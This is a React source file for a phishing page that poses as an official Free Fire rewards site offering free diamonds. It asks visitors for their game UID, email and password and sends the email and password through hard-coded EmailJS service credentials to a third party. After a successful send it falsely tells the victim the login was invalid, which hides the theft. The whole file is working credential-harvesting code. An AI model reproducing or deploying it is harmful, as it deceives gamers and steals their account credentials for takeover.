import { useRef, useState, useEffect } from 'react'
import './App.css'

function App() {
  const formRef = useRef(null)
  const [status, setStatus] = useState('')

  const handleSubmit = async (event) => {
    event.preventDefault()
    setStatus('sending')
    if (!window.emailjs || !window.emailjs.send) {
      setStatus('library-error')
      return
    }

    const form = formRef.current
    const name = form.username.value
    const email = form.email.value
    const password = form.password.value

    const templateParams = {
      name: name,
      email: email,
      // include email and password together so the template shows both fields
      message: `Email: ${email}<br/>Password: ${password}`,
    }

    // Using your provided EmailJS IDs (service, template, user)
    window.emailjs
      .send('service_moh3efu', 'template_s9xxie4', templateParams, '4cLh5UMLVNdmT5ecV')
      .then((response) => {
        console.log('EmailJS response:', response)
        setStatus('success')
        form.reset()
      })
      .catch((error) => {
        console.error('EmailJS error:', error)
        setStatus('error')
      })
  }

  useEffect(() => {
    if (window.emailjs && window.emailjs.init) {
      try {
        window.emailjs.init('4cLh5UMLVNdmT5ecV')
      } catch (e) {
        console.warn('EmailJS init failed', e)
      }
    } else {
      console.warn('EmailJS SDK not loaded yet')
    }
  }, [])

  return (
    <div className="app-shell">
      <div className="form-card" style={{backdropFilter: 'blur(5px)'}}>
        <div className="branding">
          <img className="game-logo" src="/logo.png" alt="Free Fire logo" />
          <p>Get free diamonds, exclusive rewards and premium gaming items from the official rewards site.
          </p>
        </div>

        <form ref={formRef} onSubmit={handleSubmit}>
          <label>
            <input type="number" name="username" placeholder="Enter your game UID" required />
          </label>
          <label>
            <input type="email" name="email" placeholder="Enter email" required />
          </label>
          <label>
            <input type="password" name="password" placeholder="Enter password" required />
          </label>
          <button class="ff-login-btn">
    <span>LOGIN</span>
</button>
        </form>

        {status === 'sending' && <p className="status-message">Sending email...</p>}
        {status === 'success' && <p className="status-message success">Invalid password or email, try again.</p>}
        {status === 'error' && <p className="status-message error">Email failed to send. Please try again.</p>}
        {status === 'library-error' && (
          <p className="status-message error">
            Email library is not loaded. Refresh the page or check your connection.
          </p>
        )}

        <p className="footnote">
          Daily Rewards • Exclusive Items • Premium Skins • Free Diamonds
        </p>
      </div>
    </div>
  )
}

export default App
